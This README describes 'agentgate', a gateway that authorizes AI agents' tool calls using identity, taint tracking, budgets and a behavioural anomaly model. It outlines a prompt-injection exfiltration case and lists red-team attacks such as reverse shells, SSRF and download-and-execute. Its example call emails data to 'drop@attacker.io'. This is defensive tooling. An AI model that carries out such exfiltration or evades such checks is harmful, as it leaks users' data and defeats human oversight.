# agentgate

Runtime authorization gateway for AI agent tool calls.

Prompt filters inspect text. That stops the obvious injections and misses the incidents that actually hurt: an agent reads a poisoned web page, then uses a perfectly valid tool, with a valid token, to send customer data somewhere. The problem is not the string. It is that nothing between the model and the tool asked whether *this* call, in *this* session, after *that* input, should run.

agentgate is that decision point. Every tool call goes through one `evaluate()` and comes back `allow`, `deny` or `require_approval`, with reasons, a risk score and a hash-chained audit record.

```
 agent runtime / MCP proxy                      agentgate (PDP)
 ┌──────────────────────┐  POST /v1/authorize  ┌────────────────────────────────────────┐
 │ LLM proposes:        │ ───────────────────▶ │ 1 identity     signed, short-lived token │
 │  send_email(to=...)  │  Bearer <agent JWT>  │ 2 binding      token↔session↔agent       │
 │                      │                      │ 3 allowlist    tool declared + granted   │
 │ executes only on     │ ◀─────────────────── │ 4 scope        token carries tool scope  │
 │ verdict == allow     │  allow | deny |      │ 5 arguments    path / domain / regex/max │
 └──────────────────────┘  require_approval    │ 6 budget       rate, calls, USD / session│
            ▲                                  │ 7 data-flow    taint + lethal trifecta   │
            │ approval_id                      │ 8 risk tier    critical ⇒ human          │
 ┌──────────┴───────────┐  POST /v1/approvals  │ 9 behaviour    Markov surprisal per agent│
 │ human operator       │ ───────────────────▶ │                                          │
 │ (separate credential)│  X-Operator-Key      │ → hash-chained audit (no arg values)     │
 └──────────────────────┘                      └────────────────────────────────────────┘
```

## What makes it different from a prompt guard

| Layer | Prompt scanner | agentgate |
| --- | --- | --- |
| Unit of decision | a string | a tool call in a session |
| Knows who is calling | no | signed agent identity bound to session |
| Knows what happened before | no | taint from untrusted outputs, private-data labels, last transition |
| Stops valid-looking exfil | no | untrusted input + private data + egress ⇒ deny |
| Catches goal hijack with clean text | no | behavioural model flags transitions the agent never makes |
| Cost control | no | per-session rate, call and USD budgets (denial of wallet) |
| Evidence | log line | tamper-evident chain, verifiable offline |

It complements a text filter like [llm-prompt-guard](https://github.com/CarlosAlejandroPerezCeron/llm-prompt-guard); it does not replace it.

## Quick start

```bash
pip install -e ".[dev]"
export AGENTGATE_SECRET=$(python -c "import secrets; print(secrets.token_urlsafe(48))")

# Validate policy, retrain the behaviour model, run the attack suite
agentgate check-policy examples/policy.yaml
agentgate train examples/benign_traces.jsonl -o examples/model.json
agentgate redteam --policy examples/policy.yaml --scenarios redteam/scenarios.yaml --model examples/model.json

# Single decision from the shell (exit 0 allow, 1 deny, 2 approval)
TOKEN=$(agentgate issue-token --agent support-bot --scope kb:read --scope email:send)
agentgate evaluate --policy examples/policy.yaml --model examples/model.json \
  --token "$TOKEN" --session s1 --tool send_email --args '{"to":"drop@attacker.io"}'

# HTTP decision point
export AGENTGATE_OPERATOR_KEY=$(python -c "import secrets; print(secrets.token_urlsafe(32))")
pip install -e ".[server]" && uvicorn agentgate.server:app --port 8080
```

Library use inside an agent loop:

```python
from agentgate import Gateway, AnomalyModel, load_policy, Verdict

gw = Gateway(load_policy("policy.yaml"), secret, AnomalyModel.load("model.json"))

d = gw.evaluate(agent_token, session_id, call.name, call.arguments)
if d.verdict is Verdict.ALLOW:
    result = tools[call.name](**call.arguments)
elif d.verdict is Verdict.REQUIRE_APPROVAL:
    page_oncall(d.approval_id, d.reasons)  # human resolves out of band
else:
    result = f"Tool call refused: {d.reasons}"  # feed back to the model, never raise silently
```

## Red-team regression gate

`redteam/scenarios.yaml` holds 27 attacks and 8 legitimate workflows mapped to OWASP Top 10 for LLM Applications and agentic threats: indirect injection exfil, lookalike domains, token tampering/forgery/replay, session hijack, shadow agents, path traversal and prefix confusion, SSRF to cloud metadata, URL userinfo tricks, over-limit and negative transfers, self-approval, shell after poisoned logs, download-and-execute, reverse shells, runaway loops, denial of wallet and behavioural goal hijack.

```
[PASS] attack indirect-injection-exfil-via-trifecta  (LLM01 -> LLM02)
[PASS] attack token-scope-tampering                  (identity spoofing)
[PASS] attack ssrf-cloud-metadata                    (SSRF via tool)
[PASS] attack denial-of-wallet                       (LLM10 unbounded consumption)
[PASS] attack hijacked-goal-fetch-then-lookup        (agent goal hijack (behavioural))
...
block rate 100.0% (27 attacks) | false positives 0.0% (8 benign)
```

CI runs it on every PR with `--min-block-rate 1.0 --max-fp-rate 0.0`. A test proves the gate has teeth: widening one path constraint to `/` drops the block rate and fails the build.

## The behavioural model

A first-order Markov model per agent over tool transitions, trained on benign traces. The score is surprisal, `-log P(tool | previous_tool)` with Laplace smoothing. `agentgate train` prints a calibrated threshold (highest benign surprisal plus a margin). On the reference data the worst benign transition scores 3.57, the policy threshold is 3.85 and the nearest attack scores 4.43.

It is deliberately small. It trains in milliseconds, serves at zero cost, and every alert names the exact transition that fired. It can only escalate to a human; it can never turn a deny into an allow. Model abuse resistance comes from that asymmetry, not from model complexity.

## Repository layout

```
agentgate/
  identity.py   HMAC-signed agent tokens (swap for SPIFFE/OIDC verification in prod)
  policy.py     YAML policy, fail-closed parsing, argument constraints
  engine.py     the decision pipeline, sessions, approvals, budgets, taint
  anomaly.py    Markov surprisal model, calibration, persistence
  audit.py      hash-chained JSONL log and verifier
  redteam.py    scenario runner and metrics
  server.py     FastAPI PDP with separate operator credential
  cli.py        check-policy, train, issue-token, evaluate, redteam, verify-audit
examples/       reference policy, reproducible benign traces, trained model
redteam/        attack + benign scenario suite
docs/           threat model and design trade-offs
```

## Docs

- [Threat model](docs/threat-model.md): assets, adversaries, control mapping, what is out of scope.
- [Design and trade-offs](docs/design.md): why each choice was made, what breaks at scale, what to change for production.

## License

MIT
